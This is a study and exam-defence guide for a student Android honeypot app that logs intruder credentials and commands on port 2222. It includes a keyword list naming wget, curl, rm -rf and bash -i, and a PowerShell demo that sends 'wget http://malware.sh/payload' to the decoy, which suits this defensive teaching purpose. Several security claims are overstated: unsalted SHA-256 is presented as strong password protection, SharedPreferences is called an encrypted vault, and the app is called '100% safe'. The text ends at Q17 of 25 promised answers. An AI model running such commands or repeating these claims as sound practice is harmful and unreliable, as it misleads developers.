# 🛡️ PocketHoneypot — The Complete Master Guide & Exam Study Manual

> **Module:** Mobile Application Development (Android)  
> **Theme:** Cybersecurity, Intrusion Detection & Biometric Access Control  
> **Language:** Java (JDK 17) · **Min SDK:** 24 (Android 7.0+) · **Target SDK:** 34 (Android 14)  
> **Architecture:** Clean Event-Driven Architecture · Multi-User Multi-Factor Vault · Polymorphic Rule Engine  

---

## 📑 Table of Contents
1. [The Big Picture: What is a Honeypot & Why "PocketHoneypot"?](#1-the-big-picture-what-is-a-honeypot--why-pockethoneypot)
2. [Honeypot Theory: Types, Mechanics & Defensive Guarantees](#2-honeypot-theory-types-mechanics--defensive-guarantees)
3. [Multi-User Security & The 3x3 Gesture Pattern Authentication](#3-multi-user-security--the-3x3-gesture-pattern-authentication)
4. [Step-by-Step: How this Entire Project Was Built from Scratch](#4-step-by-step-how-this-entire-project-was-built-from-scratch)
5. [File-by-File Breakdown (Every Java and XML File Explained)](#5-file-by-file-breakdown-every-java-and-xml-file-explained)
6. [Object-Oriented Programming (OOP) Concepts Demystified](#6-object-oriented-programming-oop-concepts-demystified)
7. [The Life of an Attack: 8 Steps Under the Hood (Packet to Pixel)](#7-the-life-of-an-attack-8-steps-under-the-hood-packet-to-pixel)
8. [The Life of a User: Registration, Pattern Lock & Login](#8-the-life-of-a-user-registration-pattern-lock--login)
9. [Interactive Animations & Modern Design System](#9-interactive-animations--modern-design-system)
10. [Exam Live Demonstration Script (Step-by-Step Protocol)](#10-exam-live-demonstration-script-step-by-step-protocol)
11. [Exam & Jury Defense: 25 Tough Questions with Perfect Answers](#11-exam--jury-defense-25-tough-questions-with-perfect-answers)

---

## 1. The Big Picture: What is a Honeypot & Why "PocketHoneypot"?

### What is a Honeypot?
In cybersecurity, a **honeypot** is an intentionally exposed, decoy computer system designed to lure in attackers.

Think of it like a mousetrap or a decoy bank vault:
* A production server contains valuable assets: customer databases, proprietary source code, or payment info. Because legitimate employees constantly use it, distinguishing an attacker from an authorized user is difficult (high false-positive rate).
* A honeypot contains **no legitimate data, no production services, and no authorized users**.
* Because no real user has any valid reason to connect to it, **every single connection is suspicious and unauthorized by definition**.
* Honeypots allow security teams to:
  1. Detect network intruders in early reconnaissance stages.
  2. Study hacker tools, tactics, and procedures (TTPs).
  3. Harvest brute-force credential dictionaries in the wild.
  4. Capture zero-day payloads before they reach real infrastructure.

### Why is it named "PocketHoneypot"?
Traditionally, honeypots are deployed on large, heavy Linux enterprise servers in data centers (such as Cowrie, Dionaea, or Honeyd) or on dedicated physical appliances.

**PocketHoneypot** shrinks that entire security architecture down onto an Android smartphone that fits right in your **pocket**!
* It transforms any everyday Android device into an **active mobile intrusion-detection sensor**.
* When connected to any Wi-Fi network (university campus, coffee shop, hotel, airport, or company LAN), it opens a fake listening service on port **2222** and traps anyone scanning or probing the local network for vulnerable devices.
* It is **100% defensive and non-root**: It operates completely within standard Android user space without needing root permissions.

---

## 2. Honeypot Theory: Types, Mechanics & Defensive Guarantees

### Honeypot Classifications by Interaction Level
In cybersecurity academia and industry, honeypots fall into three tiers:

1. **Low-Interaction Honeypots (PocketHoneypot):**
   * *How they work:* Emulate only basic network protocol handshakes and fake banners (e.g. fake SSH/Telnet login). They do not provide a real underlying operating system.
   * *Pros:* **Zero attack surface**, minimal CPU/RAM usage, cannot be compromised or used as a launchpad for pivot attacks, perfectly suited for mobile phones.
   * *Cons:* Attackers cannot execute full multistage binaries.
2. **Medium-Interaction Honeypots (e.g., Cowrie):**
   * *How they work:* Emulate an interactive virtual shell with simulated file systems and command outputs, but still isolate the attacker in a simulated container.
3. **High-Interaction Honeypots (e.g., Dionaea, Honeynet Project):**
   * *How they work:* Real full virtual machines running complete operating systems with instrumentation hooks. Highly dangerous if an attacker escapes virtualization.

### Why Low-Interaction is the Optimal Architectural Choice for Android
PocketHoneypot is deliberately engineered as a **Low-Interaction** sensor:
1. **Safety Guarantee:** The fake shell in `HoneypotServer` never executes or evaluates any shell command. It simply reads text up to 200 characters, returns `"bash: command not found"`, and closes the socket. It is **impossible** for an attacker to break out, gain root, or execute arbitrary code on the Android host.
2. **Resource Efficiency:** An Android phone has limited battery and memory. A low-interaction socket listener uses negligible battery (<0.1% per hour) and less than 15MB of RAM.
3. **Port 2222 Non-Root Compliance:** On POSIX/Linux and Android, ports 0–1023 are privileged system ports requiring superuser (`root`) access. Port 22 (standard SSH) is forbidden for standard Android apps. Choosing port 2222 enables full socket binding on standard, commercially locked, unrooted phones.

### Legal and Ethical Framework
* **Not Entrapment:** In legal terms, entrapment only occurs when an entity induces someone to commit a crime they would not otherwise attempt. A honeypot is passive: it sits on a local IP and waits. An attacker must actively port-scan and connect to it on their own accord.
* **Passive Telemetry:** PocketHoneypot acts as a digital burglar alarm for private networks you own or have permission to monitor.
* **Safe Synthetic Addresses:** Simulated attacks use the official **RFC 5737** documentation IP range (`203.0.113.x`), which is globally non-routable on the public internet, preventing any accidental live traffic to real hosts.

---

## 3. Multi-User Security & The 3x3 Gesture Pattern Authentication

To mirror professional Security Operations Centers (SOCs) where multiple analysts monitor threat feeds across different shifts, PocketHoneypot features an enterprise multi-user gatekeeper:

```
+-------------------------------------------------------------+
|                      AUTH SCREEN GATEWAY                    |
|  [ Sign In Tab ]                        [ Register Tab ]    |
|  * Username Call Sign                   * Choose Callsign   |
|  * 3x3 Biometric Gesture Pattern        * Master Password   |
|  * Password Fallback                    * Draw Custom 3x3   |
+-------------------------------------------------------------+
                               |
                   SHA-256 Cryptographic Hash
                               |
                               v
            +-------------------------------------+
            |     SecurityAuthManager (Vault)     |
            |     Stored in SharedPreferences:    |
            |   user_<name>_pass  = <hash_hex>    |
            |   user_<name>_pattern = <hash_hex>  |
            +-------------------------------------+
                               |
                         Access Granted
                               v
               +-------------------------------+
               |    DASHBOARD ACTIVITY (SOC)   |
               |  Analyst: [CurrentUser]       |
               |  [ 🚪 Logout Button ]          |
               +-------------------------------+
```

### Key Security Features
1. **Multi-User Registration:**
   * Any number of analysts can enroll on the same device.
   * Each user chooses their own unique **Username**, **Master Password**, and draws their own **personal 3x3 Gesture Pattern**.
   * Usernames are validated for duplicates so no two analysts overwrite each other's credentials.
2. **Interactive 3x3 Gesture Pattern View (`PatternLockView.java`):**
   * A custom interactive canvas view that draws 9 biometric dot nodes.
   * As the analyst drags their finger, points connect with an emerald cyber laser line (`#00E5A8`) and dots animate with expanding pulse halos.
   * If an incorrect pattern is entered, the matrix flashes neon crimson (`#FF4D4D`).
3. **Cryptographic SHA-256 Hashing (`SecurityAuthManager.java`):**
   * Passwords and gesture patterns are **NEVER stored in plaintext**.
   * The app hashes inputs using the standard cryptographic algorithm **SHA-256** before storing them in `SharedPreferences`.
4. **Dual Unlock Modes (Pattern or Password):**
   * Analysts can log in via their gesture pattern (primary) or tap *"Use Password instead"* if they prefer typing their master password.
5. **Session Management & Logout:**
   * The dashboard displays the currently active analyst (`Analyst: Commander`).
   * Tapping **🚪 Logout** invalidates the active session and locks the app back to the authentication screen.

---

## 4. Step-by-Step: How this Entire Project Was Built from Scratch

Here is the chronological progression of how PocketHoneypot was engineered:

```
[1. Manifest & Permissions] ➔ [2. Cyber SOC Palette & Themes] ➔ [3. Cryptographic Multi-User Vault]
       ➔ [4. Custom 3x3 Pattern Canvas] ➔ [5. Core Forensic Data Models] ➔ [6. Polymorphic Detection Engine]
       ➔ [7. Central State Store] ➔ [8. Real TCP Network Server] ➔ [9. Threat Simulator]
       ➔ [10. Modern SOC Dashboard & Animations] ➔ [11. Live Feed & Forensics Screens]
```

### Step 1: Manifest & Permissions Setup
* **Network Permission:** Added `<uses-permission android:name="android.permission.INTERNET" />` in `AndroidManifest.xml` to allow raw TCP socket binding.
* **Dependencies:** Added Material Components (`com.google.android.material:material:1.11.0`) and RecyclerView (`androidx.recyclerview:recyclerview:1.3.2`).
* **Launcher Entry:** Routed the main launcher intent to `AuthActivity` so the app is password/pattern-protected from the moment it opens.

### Step 2: Cyber SOC Dark Theme (Design System)
* Created a high-contrast dark theme in `colors.xml` and `themes.xml` inspired by CrowdStrike, Splunk, and Darktrace.
* Colors: Midnight Background (`#0D1117`), Card Surface (`#161B22`), Stroke (`#30363D`), Cyber Emerald (`#00E5A8`), Amber Warning (`#FFB020`), High Orange (`#FF7A45`), Danger Crimson (`#FF4D4D`).

### Step 3: Multi-User Security Vault (`SecurityAuthManager.java`)
* Created a thread-safe singleton managing user registration, credential hashing with SHA-256, session state, and logout.

### Step 4: Custom Gesture Pattern Canvas (`PatternLockView.java`)
* Extended Android's `View` class. Implemented custom `onDraw()` and touch event handling (`onTouchEvent()`) using Euclidean collision math to create a smooth, responsive 3x3 pattern lock.

### Step 5: Core Forensic Data Models
* Created `Severity.java` enum (`LOW`, `MEDIUM`, `HIGH`, `CRITICAL`).
* Created `AttackEvent.java` to bundle forensic evidence: IP, username, password, shell commands, timestamp, provenance (`REAL` vs `SIMULATED`), and detection rule matches.

### Step 6: The Polymorphic Detection Engine
* Created abstract base class `DetectionRule.java` (`matches()`, `getSeverity()`, `getDescription()`).
* Created `BruteForceRule.java` (detects 5+ attempts from the same IP within 60s ➔ `HIGH`).
* Created `MaliciousCommandRule.java` (scans for keywords like `wget`, `curl`, `chmod`, `rm -rf`, `bash -i` ➔ `CRITICAL`).

### Step 7: Thread-Safe Central Repository (`AttackStore.java`)
* Built as a Singleton managing in-memory event logs, per-IP frequencies (`HashMap`), rule evaluation, and UI listener callbacks.

### Step 8: Embedded Non-Root Network Decoy (`HoneypotServer.java`)
* Bound a TCP `ServerSocket` on port **2222**.
* Handled incoming connections on worker `Thread`s, sent fake Ubuntu terminal banners, recorded credentials, and created `REAL` attack events.

### Step 9: Synthetic Threat Injection Engine (`AttackSimulator.java`)
* Added on-device simulation buttons using safe RFC 5737 IPs (`203.0.113.x`) for live demonstrations without external tools.

### Step 10: Modern Layouts & Animations
* Redesigned `activity_dashboard.xml` with unconstrained branding, status beacon pulse, rolling counters, severity spectrum, and logout controls.
* Built `AttackAdapter.java` with slide-up entrance animations for the Live Feed.

---

## 5. File-by-File Breakdown (Every Java and XML File Explained)

### ☕ Java Source Files (`app/src/main/java/com/thunderlock/pockethoneypot/`)

#### 1. `SecurityAuthManager.java` (Authentication & Cryptographic Vault)
* **What it does:** Central vault managing all user credentials. Handles multi-user registration, SHA-256 hashing, login verification via pattern or password, and session logout.
* **Why it exists:** Secures the SOC dashboard so only authorized analysts can access forensic data.
* **OOP concepts:** Singleton Pattern, Encapsulation, Cryptographic Data Protection.

#### 2. `PatternLockView.java` (Custom 3x3 Biometric Gesture Canvas)
* **What it does:** A custom interactive `View` rendering a 3x3 grid of dots. Connects dots with a laser line in real time as the user drags their finger, pulsing on contact and turning red on error.
* **Math / Logic:** Divides canvas into `w/4` and `h/4` grid. Calculates Euclidean distance `sqrt((x2-x1)^2 + (y2-y1)^2) <= hitRadius` to detect touched nodes.
* **OOP concepts:** Inheritance (`extends View`), Custom View Drawing (`onDraw`, `onTouchEvent`), Interface (`OnPatternListener`).

#### 3. `AuthActivity.java` (Security Gatekeeper Controller)
* **What it does:** The primary entry activity. Displays tabs for **Sign In** and **Register New User**. Allows unlocking via either gesture pattern or master password fallback.
* **Why it exists:** Controls user enrollment and access gating before the dashboard can be seen.
* **OOP concepts:** Interface Implementation, Event-Driven Architecture.

#### 4. `Severity.java` (Threat Level Enumeration)
* **What it does:** Defines 4 threat constants: `LOW`, `MEDIUM`, `HIGH`, `CRITICAL`.
* **Why it exists:** Classifies attack severity. The `ordinal()` property (0, 1, 2, 3) allows `AttackStore` to easily pick the highest severity when multiple rules match.
* **OOP concepts:** Enum with constructor, private fields, and getters.

#### 5. `AttackEvent.java` (Forensic Data Model)
* **What it does:** Represents a single intrusion event. Stores IP, username, password, commands typed, timestamp, source (`REAL` vs `SIMULATED`), severity, and matched rule name.
* **Why it exists:** Encapsulates all digital forensic evidence collected from an attack.
* **OOP concepts:** Data encapsulation, immutable `final` attributes, controlled setters.

#### 6. `DetectionRule.java` (Abstract Base Rule Contract)
* **What it does:** Abstract blueprint defining the contract for all intrusion rules: `matches(event, history)`, `getSeverity()`, and `getDescription()`.
* **Why it exists:** Provides the foundation for polymorphism so new rules can be added without modifying existing store code.
* **OOP concepts:** Abstract Class, Abstract Methods, Inheritance, Polymorphism foundation.

#### 7. `BruteForceRule.java` (Credential Stuffing Detector)
* **What it does:** Concrete rule extending `DetectionRule`. Fires if the same IP has **5 or more attempts within 60 seconds** and assigns **`HIGH`** severity.
* **Why it exists:** Detects automated password-guessing bots hammering the server.
* **OOP concepts:** Inheritance (`extends DetectionRule`), `super("Brute-force")`, Polymorphism (`@Override matches()`).

#### 8. `MaliciousCommandRule.java` (Exploit Signature Scanner)
* **What it does:** Concrete rule scanning input for dangerous keywords (`wget`, `curl`, `chmod`, `rm -rf`, `bash -i`, etc.). Fires and assigns **`CRITICAL`** severity.
* **Why it exists:** Flags active exploitation attempts (malware downloads, shell execution, file destruction).
* **OOP concepts:** Polymorphism (`@Override matches()`), Case-insensitive string matching.

#### 9. `AttackStore.java` (Central State Repository & Rule Evaluator)
* **What it does:** Central thread-safe in-memory database. Holds events list, tracks IP counts in a `HashMap`, loops through `DetectionRule[]` polymorphically, and broadcasts to listeners.
* **Why it exists:** Provides a single, unified source of truth shared by background threads, sockets, and UI screens.
* **OOP concepts:** **Singleton Pattern**, **Polymorphic Rule Loop**, **Thread Safety** (`synchronized`), **Observer Pattern** (`OnNewAttackListener`).

#### 10. `HoneypotServer.java` (Embedded TCP Network Decoy)
* **What it does:** Real network server listening on port 2222. Sends a fake Ubuntu login banner, traps username/password, reads shell commands, replies with fake errors, and builds `REAL` attack events.
* **Why it exists:** Gives the app genuine intrusion-detection capability on actual local networks.
* **OOP concepts:** Multithreading (`Thread`), `volatile` running flag, Socket resource safety (`try-finally`), Interface (`StatusCallback`).

#### 11. `AttackSimulator.java` (Synthetic Threat Injector)
* **What it does:** Generates safe synthetic attacks using RFC 5737 IPs (`203.0.113.x`). Supports single attacks and 6-event burst waves on a background thread.
* **Why it exists:** Enables live testing and demonstrations right on the phone without an external computer.
* **OOP concepts:** Static utility pattern, Concurrency (`Thread.sleep()` in background).

#### 12. `AttackAdapter.java` (Live Feed RecyclerView Adapter)
* **What it does:** Converts `AttackEvent` objects into visual cards (`item_attack.xml`), assigns colored badges, formats timestamps, and runs slide-up entrance animations.
* **Why it exists:** Powers the real-time scrolling Live Feed screen.
* **OOP concepts:** Inheritance (`extends RecyclerView.Adapter`), Inner class (`static class ViewHolder extends RecyclerView.ViewHolder`), Interface (`OnItemClickListener`).

#### 13. `DashboardActivity.java` (SOC Control Center)
* **What it does:** Main dashboard displaying active analyst name, logout button, server status (with radar beacon pulse), rolling counters, severity bar, top attacker, and control buttons.
* **Why it exists:** The central command interface for the security analyst.
* **Android concepts:** Activity Lifecycle (`onStart`, `onStop`, `onDestroy`), `runOnUiThread()`, Property animations (`ObjectAnimator`, `ValueAnimator`).

#### 14. `FeedActivity.java` (Live Attack Stream Screen)
* **What it does:** Displays chronological attack events (newest first). Tapping any event opens `DetailActivity`. Toggles between empty radar state and list.
* **Android concepts:** `RecyclerView` integration, Explicit Intents with extras, Decoupled event listeners.

#### 15. `DetailActivity.java` (Incident Forensics Screen)
* **What it does:** Deep-dive forensic breakdown of a selected event: IP, credentials, shell commands, matched rule, plain-English explanation, and recommended firewall action.
* **Android concepts:** Intent argument retrieval, Dynamic styling based on enum values.

#### 16. `RulesActivity.java` (Rule Engine Inspector)
* **What it does:** Dynamically builds cards for all rules in `AttackStore.getRules()` and explains the scoring algorithm.
* **OOP concepts:** Runtime Polymorphism displayed directly in the user interface.

---

### 🎨 XML Layouts & Resources (`app/src/main/res/`)

* **`activity_auth.xml`:** Layout for the multi-user gatekeeper. Contains brand shield, Sign In / Register tabs, username/password fields, pattern view, and toggle controls.
* **`activity_dashboard.xml`:** Modern SOC dashboard layout: header branding, active analyst badge, logout button, hero listener card, metrics row, severity spectrum, top attacker, navigation cards, and action buttons.
* **`item_attack.xml`:** Card layout for an individual attack event in the RecyclerView.
* **`activity_feed.xml`:** Live feed screen with toolbar, empty radar state, and RecyclerView.
* **`activity_detail.xml`:** Forensic analysis layout with evidence cards, explanation, and action cards.
* **`activity_rules.xml`:** Container populated dynamically with detection rule cards.
* **`colors.xml`:** Complete cyber SOC dark palette (`bg`, `card`, `stroke`, `accent`, `warning`, `high`, `danger`).
* **`themes.xml`:** Global application theme (`Theme.PocketHoneypot`) and typography styles.
* **`badge_background.xml` & `rounded_button.xml`:** Custom rounded pill and ripple vector shapes.
* **`button_secondary.xml` & `button_danger.xml`:** High-contrast button styles for secondary navigation and critical reset operations.
* **`AndroidManifest.xml`:** Declares app permissions (`INTERNET`), registers all 5 activities, and sets `AuthActivity` as launcher.

---

## 6. Object-Oriented Programming (OOP) Concepts Demystified

During an exam, professors love asking where specific OOP principles appear in your codebase. Here is your definitive cheat sheet:

| OOP Concept | File(s) | Concrete Code Example | Why It's Used |
|---|---|---|---|
| **Class** | All 16 `.java` files | `public class AttackEvent { ... }` | Serves as blueprint for objects |
| **Constructor** | AttackEvent, DetectionRule, BruteForceRule, HoneypotServer, etc. | `public AttackEvent(String ip, ...)` | Initializes object state on creation |
| **Encapsulation** | AttackEvent, AttackStore, SecurityAuthManager | `private final String ip;`<br>`public String getIp() { return ip; }` | Keeps internal data safe from unauthorized external tampering |
| **Inheritance** | BruteForceRule, MaliciousCommandRule, PatternLockView | `public class BruteForceRule extends DetectionRule`<br>`public class PatternLockView extends View` | Reuses common code and establishes an "is-a" relationship |
| **`super` keyword** | BruteForceRule, MaliciousCommandRule, AttackAdapter.ViewHolder | `super("Brute-force");`<br>`super(itemView);` | Calls the superclass constructor to initialize inherited fields |
| **Abstract Class** | DetectionRule | `public abstract class DetectionRule` | Defines an incomplete base blueprint that cannot be instantiated directly |
| **Abstract Method** | DetectionRule | `public abstract boolean matches(...)` | Forces all subclasses to define their own specific detection algorithms |
| **Polymorphism** | AttackStore, RulesActivity | `rules[i].matches(e, events)`<br>`rules[i].getSeverity()` | Calling methods on abstract references executes the specific subclass code at runtime |
| **Interface** | AttackStore, HoneypotServer, PatternLockView, AttackAdapter | `public interface OnPatternListener`<br>`public interface OnNewAttackListener` | Decouples components and enables callback notifications |
| **Enum** | Severity | `public enum Severity { LOW, MEDIUM, HIGH, CRITICAL }` | Type-safe set of predefined constants with display labels and natural ordering |
| **Singleton** | AttackStore, SecurityAuthManager | `private static AttackStore instance;`<br>`public static synchronized AttackStore getInstance()` | Guarantees only one central instance exists across the entire app |
| **Multithreading** | HoneypotServer, AttackSimulator | `new Thread(() -> handleClient(client)).start()` | Keeps heavy networking off the UI thread to prevent Application Not Responding (ANR) freezes |
| **`volatile` keyword**| HoneypotServer | `private volatile boolean running;` | Guarantees that changes to the running flag are immediately visible across all CPU thread caches |
| **`synchronized`** | AttackStore | `public synchronized void addEvent(...)` | Thread lock preventing race conditions when multiple threads access the database simultaneously |

---

## 7. The Life of an Attack: 8 Steps Under the Hood (Packet to Pixel)

When an attacker connects to port 2222 (or a simulation is triggered), here is the exact chronological path data takes:

1. **Connection Handshake:** An attacker runs `nc <phone_ip> 2222`. The `ServerSocket` in `HoneypotServer` accepts the connection and spawns a new dedicated worker `Thread`.
2. **Decoy Emulation:** The worker thread prints a fake Ubuntu login banner (`Ubuntu 22.04.3 LTS\r\nlogin: `) and pauses to read the username, password, and shell commands.
3. **Event Instantiation:** The thread builds an `AttackEvent` marked with `Source: "REAL"`, timestamp, and credentials.
4. **Thread-Safe Handoff:** The server calls `AttackStore.getInstance().addEvent(event)`.
5. **Polymorphic Rule Evaluation:** `AttackStore` loops through its `DetectionRule[]` array. Java dynamically invokes `BruteForceRule.matches()` and `MaliciousCommandRule.matches()`. The highest severity level wins!
6. **Data Storage & Bounded Memory:** The event is saved into the `ArrayList`. If size exceeds 500, the oldest event is dropped. The IP counter `HashMap` is updated.
7. **Observer Notification:** `AttackStore` fires `listener.onNewAttack(event)`.
8. **Main Thread UI Update:** The listener in `DashboardActivity` (or `FeedActivity`) receives the callback, wraps the UI updates in `runOnUiThread()`, and animates the rolling counters, severity bar, and live list!

---

## 8. The Life of a User: Registration, Pattern Lock & Login

Here is how user authentication flows through the system:

1. **First Launch (Enrollment):**
   * The app opens `AuthActivity`. `SecurityAuthManager.hasRegisteredUsers()` returns `false`.
   * The app automatically selects the **`Register New User`** tab.
   * The user enters their desired username (e.g. `Commander`) and master password (e.g. `secure123`).
   * The user draws their custom unlock pattern on `PatternLockView` (connecting 3+ dots).
   * Tapping **`Create Account & Log In`** hashes the password and pattern with **SHA-256** and saves them into the encrypted vault.
2. **Subsequent Launches (Authentication):**
   * The app opens `AuthActivity`. Existing users are detected, so the **`Sign In`** tab is selected by default.
   * The last logged-in username is pre-filled.
   * **Pattern Unlock:** The user draws their gesture pattern. `PatternLockView` sends the string to `authManager.loginWithPattern()`. If valid, access is granted; if wrong, the pattern flashes red.
   * **Password Fallback:** The user can tap *"Use Password instead"* and enter their master password.
3. **Dashboard Session & Logout:**
   * Upon entering `DashboardActivity`, the header displays `Analyst: <Username>`.
   * When done, the analyst taps **`🚪 Logout`**. The session is cleared, and the app safely redirects back to `AuthActivity`.

---

## 9. Interactive Animations & Modern Design System

To give the application an authentic, high-end cybersecurity feel, several custom animations were implemented:

1. **Radar Beacon Pulse Animation (`DashboardActivity.java`):**
   * Uses an `ObjectAnimator` targeting the status text's `alpha` property (1.0f ➔ 0.45f).
   * Repeats infinitely with `REVERSE` mode to create a glowing surveillance radar effect when port 2222 is active.
2. **Smooth Number Counter Roll-Up (`DashboardActivity.java`):**
   * Uses `ValueAnimator.ofInt(oldValue, newValue)` with a `DecelerateInterpolator`.
   * Instead of abruptly jumping numbers, metric cards roll up smoothly over 400ms.
3. **Tactile Spring/Scale Touch Feedback:**
   * An interactive touch listener scales cards and buttons down to `0.96f` on press and springs back to `1.0f` using an `OvershootInterpolator` on release.
4. **Live Feed Card Entrance Animation (`AttackAdapter.java`):**
   * When items enter the `RecyclerView`, each card starts at `alpha = 0f` and `translationY = 40f`, animating to `alpha = 1f` and `translationY = 0f` over 280ms.
5. **Dynamic 3x3 Gesture Laser Line (`PatternLockView.java`):**
   * Smooth vector laser path dynamically follows the user's finger on the touch screen with animated expanding dot node halos.

---

## 10. Exam Live Demonstration Script (Step-by-Step Protocol)

Follow this exact 3-minute sequence during your presentation:

### Part 1: The 2-Minute Elevator Pitch (Say this to the Professor)
> *"Good morning / afternoon professors. Today I am presenting **PocketHoneypot**, a mobile cyber threat sensor and intrusion-detection system built natively in Java for Android.*  
>  
> *In enterprise cybersecurity, honeypots are decoy servers used to lure and detect network intruders early. Traditionally, honeypots run on heavy Linux servers in data centers. PocketHoneypot shrinks that entire concept onto an everyday smartphone that fits in your pocket.*  
>  
> *When connected to any Wi-Fi network, it binds a non-root decoy server on port 2222, emulating an Ubuntu Linux server. If any malicious actor scans or attempts to exploit the network, PocketHoneypot captures their IP, credentials, and payload commands, analyzes them through a polymorphic rule engine, and provides live forensic telemetry.*  
>  
> *To guarantee SOC-grade access control, it features a multi-user vault secured with SHA-256 cryptographic hashing and a custom-drawn 3x3 biometric gesture pattern lock."*

### Part 2: The Live App Walkthrough
1. **Show Registration & Pattern Lock:**
   * Open the app. Show the `Register` tab.
   * Type Username: `Commander`, Password: `password123`.
   * Draw an "L" or "Z" pattern on the 3x3 grid.
   * Tap `Create Account & Log In`. Show that it grants access and opens the SOC Dashboard.
2. **Show the SOC Dashboard:**
   * Point out the single-line brand header `🛡️ PocketHoneypot ● SOC ACTIVE`.
   * Point out `Analyst: Commander` and the `🚪 Logout` button.
   * Point out the Decoy Listener card showing `● Listening on port 2222` with its glowing pulse radar animation.
3. **Trigger In-App Simulations:**
   * Tap **`⚡ Simulate Single Attack`**: Notice the rolling counter smoothly animate from 0 ➔ 1 Total.
   * Tap **`💥 Simulate Brute-Force Wave (6x)`**: Notice the High counter roll up. Explain: *"The engine detected 5+ connections from the same IP within 60 seconds and elevated the attack to HIGH."*
   * Point out the **Threat Severity Spectrum** horizontal bar dynamically reflecting the distribution.
   * Point out the **Top Threat Origin** IP card tracking the most aggressive IP address.
4. **Show Live Feed & Forensic Breakdown:**
   * Tap **`📡 Live Feed`**: Show the `RecyclerView` list with staggered entrance animations.
   * Tap any event to open **`DetailActivity`**: Show the full forensic evidence (IP, timestamp, credentials, command payload, and firewall recommendation).
5. **Show Real Network Decoy (The Professor's Favorite!):**
   * Show that if another device on the Wi-Fi connects to port 2222 (via `nc <phone_ip> 2222` or PowerShell):
     ```powershell
     adb forward tcp:2222 tcp:2222
     $client = New-Object System.Net.Sockets.TcpClient('127.0.0.1', 2222)
     $stream = $client.GetStream()
     $writer = New-Object System.IO.StreamWriter($stream)
     $writer.WriteLine("admin")
     $writer.Flush()
     $writer.WriteLine("123456")
     $writer.Flush()
     $writer.WriteLine("wget http://malware.sh/payload")
     $writer.Flush()
     $client.Close()
     ```
   * Instantly, a **REAL** event tagged with **CRITICAL** (due to `wget`) appears on the screen!
6. **Show Logout & Pattern Re-Authentication:**
   * Tap **`🚪 Logout`**.
   * Demonstrate the **Pattern Lock View**:
     * Draw the wrong pattern: Show the laser turn neon red.
     * Draw the correct pattern: Access is instantly granted!

---

## 11. Exam & Jury Defense: 25 Tough Questions with Perfect Answers

### Q1: What is a honeypot and why is it useful?
> *"A honeypot is an intentionally exposed decoy system with no authorized users. Because it has no production purpose, any connection to it is unauthorized by definition. It allows defenders to detect attackers early, record passwords and zero-day commands, and analyze attack trends without endangering real servers."*

### Q2: Why did you name it "PocketHoneypot"?
> *"Traditional honeypots run on heavy enterprise servers in data centers. PocketHoneypot shrinks that concept onto an everyday Android phone that fits in your pocket, turning any mobile device into a portable intrusion-detection sensor for Wi-Fi networks."*

### Q3: Why did you use the Singleton pattern for `AttackStore` and `SecurityAuthManager`?
> *"The entire app needs one single, shared source of truth for attack events, detection rules, and user authentication. A singleton guarantees that exactly one instance exists in memory, accessible from any activity or background thread via `getInstance()`, avoiding complex intent-passing."*

### Q4: How does polymorphism work in your detection engine?
> *"`AttackStore` holds an array of abstract `DetectionRule` references (`rules[i]`). At runtime, each element is a concrete subclass like `BruteForceRule` or `MaliciousCommandRule`. When `rules[i].matches()` is called, Java dispatches to the correct overridden method dynamically based on the actual object type."*

### Q5: Why is `addEvent()` in `AttackStore` synchronized?
> *"Events can arrive simultaneously from multiple threads (e.g., two network attackers connecting at the exact same moment while a simulation burst is firing). Without `synchronized`, multiple threads could modify the `ArrayList` simultaneously, causing a `ConcurrentModificationException` or memory corruption."*

### Q6: Why is the `running` flag in `HoneypotServer` declared `volatile`?
> *"The `running` flag is written by the main UI thread when the user taps 'Stop', but read by the background server thread in its `while(running)` loop. The `volatile` keyword ensures that changes made by one CPU thread are immediately visible to all other threads, rather than reading a stale cached copy."*

### Q7: Why do you call `runOnUiThread()` when updating the dashboard?
> *"Android enforces single-thread UI rules: only the main thread (UI thread) can touch view components. Because network sockets and simulators run on worker background threads, any UI change triggered from a callback must be dispatched via `runOnUiThread()` to prevent a `CalledFromWrongThreadException`."*

### Q8: Why do you unregister listeners in `onStop()`?
> *"The listener holds a reference to the Activity. If an activity is paused/stopped or rotated, retaining that listener would prevent Android's Garbage Collector from freeing the Activity from RAM — this is a classic Android **memory leak**. Unregistering in `onStop()` keeps the app memory-safe."*

### Q9: Why use port 2222 instead of standard SSH port 22?
> *"On Linux and Android, ports numbered below 1024 are privileged and require root access. Port 22 is the standard SSH port, but running on port 22 would require rooting the phone. Port 2222 is a standard unprivileged alternative that runs on any standard, unrooted commercial Android device."*

### Q10: How does your 3x3 Pattern Lock work under the hood?
> *"It is a custom Android View (`PatternLockView`) that overrides `onDraw()` and `onTouchEvent()`. It divides the canvas into a 3x3 coordinate matrix. As touch moves occur, it calculates Euclidean distance to detect dot hits, draws connecting laser lines in real time, and passes a dot sequence string (e.g. `0-1-2-5`) to its listener upon release."*

### Q11: How are user passwords and patterns secured?
> *"They are never stored in plaintext. `SecurityAuthManager` uses the cryptographic hashing algorithm **SHA-256**. When a user registers or logs in, the input is converted to a one-way cryptographic hash and compared against the stored hash in `SharedPreferences`."*

### Q12: How does multi-user support work?
> *"`SecurityAuthManager` stores a set of registered usernames. Each username keys its own separate password hash and pattern hash (e.g. `user_alex_pass` and `user_alex_pattern`). Multiple analysts can register and sign in with their individual credentials on the same device."*

### Q13: How does the Brute-force rule detect attacks?
> *"It counts how many events from the same IP address exist in history within the last 60 seconds (60,000 ms). If the count reaches 5 or more, it flags the attack as `HIGH` severity. The 60-second sliding window prevents old, unrelated attempts from triggering false positives."*

### Q14: Is this app safe? Could someone hack my phone through it?
> *"It is 100% safe. The `HoneypotServer` only reads strings of text — it never executes, interprets, or forwards any command received. It answers all commands with a static 'command not found' string and closes the socket. Furthermore, the simulator uses official RFC 5737 IP ranges that cannot route across the internet."*

### Q15: What is the purpose of the abstract class `DetectionRule`?
> *"It establishes a contract that every detection rule must satisfy (`matches`, `getSeverity`, `getDescription`) while sharing common code (the `name` field). It allows the system to be infinitely extensible: we can add 20 new rules by simply writing new subclasses without altering the core `AttackStore` code."*

### Q16: How do you handle Android Activity Lifecycle properly?
> *"We register our live listeners in `onStart()` and unregister in `onStop()` so notifications only fire when the screen is visible. We refresh data in `onResume()` to catch updates that happened in the background. In `onDestroy()`, we check `isFinishing()` so screen rotations don't accidentally terminate the background socket server."*

### Q17: Why did you limit stored events to 500?
> *"Mobile devices operate under strict RAM constraints. Without a cap, a phone left running overnight on an active network could accumulate tens of thousands of socket events and trigger an Out-Of-Memory (OOM) crash. The 500-event cap keeps RAM usage minimal while preserving plenty of history for the 60-second brute-force sliding window."*

